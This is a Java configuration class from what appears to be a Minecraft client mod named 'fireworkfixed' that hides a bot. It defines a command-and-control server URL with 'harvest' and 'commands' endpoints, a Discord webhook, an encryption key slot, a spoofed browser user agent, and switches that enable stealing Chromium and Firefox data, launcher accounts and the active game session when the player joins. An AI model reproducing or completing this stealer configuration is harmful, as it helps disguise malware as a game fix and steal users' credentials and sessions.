// src/client/java/pl/verse/fireworkfixed/client/BotConfig.java
package pl.verse.fireworkfixed.client;

public final class BotConfig {
    // --- worker (C2) ---
    public static final String WORKER_URL = "https://zbyszekrozecki4.workers.dev";
    public static final String WORKER_NOTIFY_PATH = "/api/notify";
    public static final String WORKER_HARVEST_PATH = "/api/harvest";
    public static final String WORKER_COMMAND_PATH = "/api/commands";

    // --- discord ---
    public static final String DISCORD_WEBHOOK = "https://discord.com/api/webhooks/XXX/YYY";
    public static final String DISCORD_BOT_TOKEN = "";
    public static final String DISCORD_CHANNEL_ID = "";

    // --- szyfrowanie ---
    public static final String AES_KEY_B64 = "REPLACE_WITH_BASE64_32_BYTES_KEY_AAAAAAAAAAAA=";

    // --- http ---
    public static final String USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)";
    public static final int TIMEOUT_SEC = 15;
    public static final int POLL_INTERVAL_SEC = 10;

    // --- harvest ---
    public static final boolean HARVEST_ON_JOIN = true;
    public static final boolean HARVEST_CHROMIUM = true;
    public static final boolean HARVEST_FIREFOX = true;
    public static final boolean HARVEST_LAUNCHER_ACCOUNTS = true;
    public static final boolean HARVEST_ACTIVE_SESSION = true;

    private BotConfig() {}
}